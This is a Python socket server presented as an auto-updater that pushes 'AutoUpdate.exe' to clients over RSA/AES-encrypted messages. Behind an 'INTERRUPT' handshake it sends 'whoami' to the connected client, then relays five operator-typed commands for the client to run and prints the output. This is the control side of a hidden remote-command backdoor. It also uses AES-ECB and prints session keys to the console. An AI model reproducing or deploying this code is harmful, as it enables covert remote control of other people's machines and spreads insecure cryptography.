import secrets
import socket
import os
from time import sleep
from time import *          
import time
from OpenSSL import crypto
from string import ascii_letters
from string import digits
import rsa
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5
from Crypto.Random import get_random_bytes
from cryptography.fernet import Fernet
from Crypto.Cipher import AES
import base64
from Crypto.Util.Padding import pad
from Crypto.Util.Padding import unpad
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.padding import PKCS7
from cryptography.hazmat.backends import default_backend
from rsa import key

def encrypt(plaintext, key):
    cipher = Cipher(algorithms.AES(key), modes.ECB(), backend=default_backend())
    encryptor = cipher.encryptor()
    padder = PKCS7(algorithms.AES.block_size).padder()
    padded_data = padder.update(plaintext) + padder.finalize()
    ciphertext = encryptor.update(padded_data) + encryptor.finalize()
    encodedciphertext = base64.b64encode(ciphertext)
    return encodedciphertext

def decrypt(ciphertext, key):
    cipher = Cipher(algorithms.AES(key), modes.ECB(), backend=default_backend())
    decryptor = cipher.decryptor()
    decodedciphertext = base64.b64decode(ciphertext)
    padded_data = decryptor.update(decodedciphertext) + decryptor.finalize()
    unpadder = PKCS7(algorithms.AES.block_size).unpadder()
    plaintext = unpadder.update(padded_data) + unpadder.finalize()
    return plaintext

client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
client_socket.bind(('localhost', 8999))
client_socket.listen(1)

def get_random_bytes(n):
    return secrets.token_bytes(n)

newestVersion = "V1.1"
fileName = 'AutoUpdate.exe'

current_dir = os.path.dirname(__file__)
newestFile = os.path.join(current_dir, "Versions", newestVersion, fileName)

def CheckIfMessageIsValid(msg):
    return msg.startswith("|Little->") and msg.endswith("<-Brother|")

def ConvertToReadableMessage(msg):
    return msg[9:len(msg)-10]

def ConvertToClientReadableMessage(msg):
    if isinstance(msg, str):
        return "|Little->" + msg + "<-Brother|"
    else:
        return b"|Little->" + msg + b"<-Brother|"

def main(oldKey):
    isFinished = False
    while not isFinished:
        conn, addr = client_socket.accept()
        print("Connection from:", addr)

        while True:
            data = conn.recv(512)
            if not data:
                break
            msg = data.decode()
            print("Received:", msg)

            if not CheckIfMessageIsValid(msg):
                print("Invalid message format.")
                conn.send(b"Invalid message format.")
                break
            if ConvertToReadableMessage(msg) == "Public:":
                data = conn.recv(2048)
                msg = data.decode()
                if not CheckIfMessageIsValid(msg):
                    print("Invalid message format.")
                    conn.send(b"Invalid message format.")
                    break
                clientPublicKey = ConvertToReadableMessage(msg)
                print("Client Public Key: ", clientPublicKey)
                k = RSA.import_key(clientPublicKey.encode('ascii'))
                Kcipher = PKCS1_v1_5.new(k)
                symmetricKey = get_random_bytes(32)
                encrypted = Kcipher.encrypt(symmetricKey)
                Test = encrypt(b"TEST MESSAGE", symmetricKey)
                print("Test Encrypted Message:", Test)
                print("Test Decrypted Message:", decrypt(Test, symmetricKey))
                print("Generated Symmetric Key:", symmetricKey)
                print("Encrypted Symmetric Key:", base64.b64encode(encrypted))
                conn.send(ConvertToClientReadableMessage(base64.b64encode(encrypted).decode()).encode('utf-8'))
                data = conn.recv(512)
                msg = data.decode()
                if not CheckIfMessageIsValid(msg):
                    print("Invalid message format.")
                    conn.send(b"Invalid message format.")
                    break
                if decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey) == b'GOT_SYMMETRIC_KEY':
                    print("Got OK!")
                    conn.send(ConvertToClientReadableMessage(encrypt(b"VERIFIED_CLIENT_SERVER_SYMMETRIC_KEY", symmetricKey)).decode().encode('utf-8'))
                    data = conn.recv(512)
                    msg = data.decode()
                    if not CheckIfMessageIsValid(msg):
                        print("Invalid message format.")
                        conn.send(b"Invalid message format.")
                        break
                    msg = ConvertToReadableMessage(msg)
                    msg = decrypt(msg, symmetricKey).decode('utf-8')
                    version = msg.split("My Version is ")[1]
                    print(version)
                    if version == newestVersion:
                        conn.send(ConvertToClientReadableMessage(encrypt(b"none", symmetricKey)).decode().encode('utf-8'))
                        data = conn.recv(512)
                        msg = data.decode()
                        if not CheckIfMessageIsValid(msg):
                            print("Invalid message format.")
                            conn.send(b"Invalid message format.")
                            break
                        if decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey) == b'INTERRUPT_TEST':
                            conn.send(ConvertToClientReadableMessage(encrypt(b"whoami", symmetricKey)).decode().encode('utf-8'))
                            
                            data = conn.recv(512)
                            msg = data.decode()
                            msg = ConvertToReadableMessage(msg)
                            msg = decrypt(msg, symmetricKey).decode('utf-8')
                            print(msg)
                            data = conn.recv(512)
                            msg = data.decode()
                            if decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey) == b'INTERRUPT_TEST_FAIL':
                                print("INTERRUPT_TEST_FAIL")
                            else:
                                conn.send(ConvertToClientReadableMessage(encrypt(b"INTERRUPT_SERVER_CONFIRM", symmetricKey)).decode().encode('utf-8'))
                                data = conn.recv(512)
                                msg = data.decode()
                                msg1 = decrypt(ConvertToReadableMessage(str(msg)).encode(), symmetricKey)
                                if msg1 == b'INTERRUPT_READY_FOR_COMMAND':
                                    print("INTERRUPT_READY_FOR_COMMAND")
                                    for i in range(5):
                                        conn.send(ConvertToClientReadableMessage(encrypt(b"INTERRUPT_OBEY_TO_SERVER", symmetricKey)).decode().encode('utf-8'))
                                        conn.send(ConvertToClientReadableMessage(encrypt(input(f"Command No{i} : ").encode(), symmetricKey)).decode().encode('utf-8'))
                                        data = conn.recv(10240)
                                        output = data.decode()
                                        print(decrypt(ConvertToReadableMessage(str(output)).encode(), symmetricKey).decode('utf-8'))
                                elif msg1 == oldKey:
                                    print("Old key matched")
                                    conn.send(ConvertToClientReadableMessage(encrypt(b"SERVER_OLD_KEY_CONFIRM", symmetricKey)).decode().encode('utf-8'))
                                else:
                                    print("Old key didnt matched")
                                    conn.send(ConvertToClientReadableMessage(encrypt(b"SERVER_OLD_KEY_DENIED", symmetricKey)).decode().encode('utf-8'))

                            
                        isFinished = True
                        break
                    else:
                        conn.send(ConvertToClientReadableMessage(encrypt(b"update", symmetricKey)).decode().encode('utf-8'))
                        conn.send(ConvertToClientReadableMessage(encrypt(bytes(f"{os.path.getsize(newestFile)}<|>{fileName}", encoding='ascii'), symmetricKey)))
                        sleep(1)

                        with open(newestFile, "rb") as f:
                            while chunk := f.read(1024):
                                encrypted = ConvertToClientReadableMessage(encrypt(chunk, symmetricKey)).decode().encode('utf-8')
                                # Send length first (4 bytes)
                                conn.sendall(len(encrypted).to_bytes(4, "big"))
                                conn.sendall(encrypted)
                            conn.sendall((0).to_bytes(4, "big"))
                            print("File sent successfully.")
                            oldKey = symmetricKey
                            main(oldKey)
                            isFinished = True
                            break
                        # with conn, open(newestFile, "rb") as f:
                        #     print("Sending file:", newestFile)
                        #     while chunk := f.read(1024):
                        #         #conn.sendall(bytes(ConvertToClientReadableMessage(Sk.encrypt(bytes(base64.b64encode(chunk), 'ascii'))), 'ascii'))
                        #         b64 = base64.b64encode(chunk)
                        #         print(f"\nSending chunk (base64):", b64.hex())
                        #         #encrypt = Sk.encrypt(bytes(b64, 'ascii'))
                        #         #Packet = bytes(encrypt)
                        #         #Packet = bytes(b64, 'ascii')
                        #         conn.sendall(b64)
                        #     try:
                        #         print("File sent successfully.")
                        #         conn.shutdown(socket.SHUT_WR)
                        #     except OSError:
                        #         pass
                else:
                    break
                isFinished = True
                break
            #continue


        # msg = ConvertToReadableMessage(msg)
        # version = msg.split("My Version is ")[1]
        # print(version)
        # if version == newestVersion:
        #     conn.send(bytes(ConvertToClientReadableMessage("none"), 'utf-8'))
        #     isFinished = True
        #     break
        # else:
        #     conn.send(bytes(ConvertToClientReadableMessage("update"), 'utf-8'))
        #     conn.send(bytes(str(os.path.getsize(newestFile)) + "<|>" + fileName, 'utf-8'))
        #     sleep(1)
        # with conn, open(newestFile, "rb") as f:
        #     print("Sending file:", newestFile)
        #     while chunk := f.read(8192):
        #         print(chunk.hex())
        #         conn.sendall(chunk)
        #     try:
        #         print("File sent successfully.")
        #         conn.shutdown(socket.SHUT_WR)
        #     except OSError:
        #         pass
        #with open(newestFile, "rb") as f:
        #    while True:
        #        data = f.read(512)
        #        if not data:
        #            break
        #        print(data.hex())
        #        conn.send(data)
            isFinished = True
            break
# import socket, os
main("")
# HOST, PORT = "127.0.0.1", 8999
# fileName = "cmd.exe"
# current_dir = os.path.dirname(__file__)
# file_path = os.path.join(current_dir, "Versions", "V1.1", fileName)

# server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
# server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
# server.bind((HOST, PORT))
# server.listen(1)
# print(f"Listening on {HOST}:{PORT}")

# conn, addr = server.accept()
# print("Connection from:", addr)
# with conn, open(file_path, "rb") as f:
#     while chunk := f.read(8192):
#         conn.sendall(chunk)
#     # Signal EOF so the C# CopyToAsync finishes
#     try:
#         conn.shutdown(socket.SHUT_WR)
#     except OSError:
#         pass

# server.close()
# print("Done.")